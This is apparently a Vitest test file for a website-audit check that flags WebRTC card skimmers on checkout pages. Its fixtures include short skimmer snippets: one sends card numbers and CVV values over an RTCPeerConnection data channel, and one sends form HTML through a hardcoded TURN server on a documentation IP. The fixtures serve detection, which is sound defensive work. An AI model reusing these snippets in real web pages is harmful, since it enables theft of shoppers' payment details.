import { describe, expect, it } from 'vitest';
import { extractHtml } from '../../src/extract.js';
import { getCheck } from '../../src/checks/index.js';
import { analyzeScript, iceHosts, isWellKnownIceHost } from '../../src/webrtc.js';
import { ctx, page } from '../helpers/factory.js';
import type { PageRecord } from '../../src/types.js';

const SITE = 'https://shop.example.test/';
const html = (...scripts: string[]) =>
  `<!doctype html><html><head><title>t</title></head><body><main>Checkout</main>${scripts.map((s) => (s.startsWith('<') ? s : `<script>${s}</script>`)).join('')}</body></html>`;
const signals = (h: string) => extractHtml(h, SITE + 'checkout', null, SITE).webrtc;
const withHtml = (path: string, h: string, patch: Partial<PageRecord> = {}) =>
  page(path, { webrtc: extractHtml(h, 'https://example.test' + path, null, 'https://example.test/').webrtc, ...patch });
const run = (pages: PageRecord[]) => getCheck('webrtc-exfil-suspected')!.run(ctx(pages));

const SKIMMER_CARD = `
  var pc = new RTCPeerConnection({iceServers:[{urls:'stun:stun.l.google.com:19302'}]});
  var dc = pc.createDataChannel('x');
  document.querySelector('input[autocomplete="cc-number"]').addEventListener('change', function(e){
    dc.send(JSON.stringify({n:e.target.value, c:document.querySelector('[name=cvv]').value}));
  });`;
const SKIMMER_TURN = `
  const pc = new RTCPeerConnection({iceServers:[{urls:'turn:203.0.113.7:3478', username:'u', credential:'p'}]});
  const ch = pc.createDataChannel('d'); ch.onopen = () => ch.send(document.forms[0].innerHTML);`;
const CHAT_WIDGET = `
  // video support widget
  async function startCall(){
    const pc = new RTCPeerConnection();
    const stream = await navigator.mediaDevices.getUserMedia({video:true,audio:true});
    stream.getTracks().forEach(t => pc.addTrack(t, stream));
    const chat = pc.createDataChannel('chat');
    chat.onmessage = (e) => appendMessage(e.data);
  }`;
const GOOGLE_STUN_ONLY = `
  const pc = new RTCPeerConnection({iceServers:[{urls:['stun:stun.l.google.com:19302','stun:stun1.l.google.com:19302']}]});
  pc.createDataChannel('ping');`;

describe('WebRTC script analysis', () => {
  it('flags RTCPeerConnection + data channel + card fields', () => {
    const s = signals(html(SKIMMER_CARD))!;
    expect(s).toHaveLength(1);
    expect(s[0]).toMatchObject({ script: 1, dataChannel: true, suspicious: true, unknownIceHosts: [] });
    expect(s[0].cardFields).toEqual(expect.arrayContaining(['cc-*', 'cvv/cvc']));
    expect(s[0].iceHosts).toEqual(['stun.l.google.com']);
  });

  it('flags hardcoded TURN on an IP literal', () => {
    const s = signals(html(SKIMMER_TURN))!;
    expect(s[0]).toMatchObject({ suspicious: true, cardFields: [], unknownIceHosts: ['203.0.113.7'] });
  });

  it('flags unknown STUN host names and password inputs', () => {
    const a = analyzeScript(`new RTCPeerConnection({iceServers:[{urls:"stun:cdn-metrics.evil.test:3478"}]})`, 1, 'shop.example.test')!;
    expect(a).toMatchObject({ suspicious: true, unknownIceHosts: ['cdn-metrics.evil.test'] });
    const b = analyzeScript(`var p=new webkitRTCPeerConnection(null); var i=document.querySelector('input[type="password"]');`, 1, null)!;
    expect(b).toMatchObject({ suspicious: true, cardFields: ['password input'] });
    const c = analyzeScript(`pc.createDataChannel('a'); el = form.cardNumber;`, 1, null)!;
    expect(c).toMatchObject({ dataChannel: true, suspicious: true, cardFields: ['card number'] });
  });

  it('records but does not mark a legit video chat widget', () => {
    const s = signals(html(CHAT_WIDGET))!;
    expect(s[0]).toMatchObject({ dataChannel: true, suspicious: false, cardFields: [], iceHosts: [] });
  });

  it('does not mark Google STUN only', () => {
    expect(signals(html(GOOGLE_STUN_ONLY))![0]).toMatchObject({ suspicious: false, unknownIceHosts: [] });
  });

  it('treats the site own TURN server and well-known providers as known', () => {
    expect(isWellKnownIceHost('turn.example.test', 'shop.example.test')).toBe(true);
    expect(isWellKnownIceHost('global.stun.twilio.com', null)).toBe(true);
    expect(isWellKnownIceHost('stun.cloudflare.com', null)).toBe(true);
    expect(isWellKnownIceHost('198.51.100.1', 'shop.example.test')).toBe(false);
    expect(isWellKnownIceHost('turn.attacker.test', 'shop.example.test')).toBe(false);
    const s = signals(html(`new RTCPeerConnection({iceServers:[{urls:'turns:turn.example.test:443?transport=tcp'}]})`))!;
    expect(s[0]).toMatchObject({ suspicious: false, iceHosts: ['turn.example.test'] });
  });

  it('ignores card fields without WebRTC, non-JS script types and external scripts', () => {
    expect(signals(html(`document.querySelector('[autocomplete=cc-number]').focus(); var cvv = 1;`))).toBeUndefined();
    expect(signals(html(`<script type="application/ld+json">{"x":"RTCPeerConnection cc-number"}</script>`))).toBeUndefined();
    expect(signals(html(`<script type="text/template">new RTCPeerConnection(); cvv</script>`))).toBeUndefined();
    expect(signals(html(`<script src="/rtc.js"></script>`))).toBeUndefined();
    expect(signals(html('<p>no scripts</p>'))).toBeUndefined();
  });

  it('does not treat prose like "turn:left" as an ICE server', () => {
    expect(iceHosts(`label = "Take a turn:left"; u = 'stun:stun.example.org:3478'`)).toEqual(['stun.example.org']);
  });

  it('indexes inline JS scripts in document order and accepts module scripts', () => {
    const s = signals(html('var a = 1;', `<script type="module">${SKIMMER_CARD}</script>`))!;
    expect(s[0].script).toBe(2);
  });
});

describe('webrtc-exfil-suspected check', () => {
  it('is a warning in the security category', () => {
    const c = getCheck('webrtc-exfil-suspected')!;
    expect(c.severity).toBe('warning');
    expect(c.category).toBe('security');
  });

  it('warns on skimmer-like pages only', () => {
    const f = run([
      withHtml('/checkout', html(SKIMMER_CARD)),
      withHtml('/pay', html(SKIMMER_TURN, SKIMMER_CARD)),
      withHtml('/support', html(CHAT_WIDGET)),
      withHtml('/call', html(GOOGLE_STUN_ONLY)),
      withHtml('/plain', html('console.log(1)')),
    ]);
    expect(f.map((x) => x.url).sort()).toEqual(['https://example.test/checkout', 'https://example.test/pay']);
    const checkout = f.find((x) => x.url.endsWith('/checkout'))!;
    expect(checkout.message).toMatch(/Inline script #1 uses WebRTC \(data channel\) and references cc-\*/);
    const pay = f.find((x) => x.url.endsWith('/pay'))!;
    expect(pay.message).toMatch(/203\.0\.113\.7/);
    expect(pay.message).toMatch(/2 such scripts/);
  });

  it('skips pages without the field (older crawls) and failed pages', () => {
    expect(run([page('/old'), withHtml('/err', html(SKIMMER_CARD), { status: 500 })])).toEqual([]);
  });
});
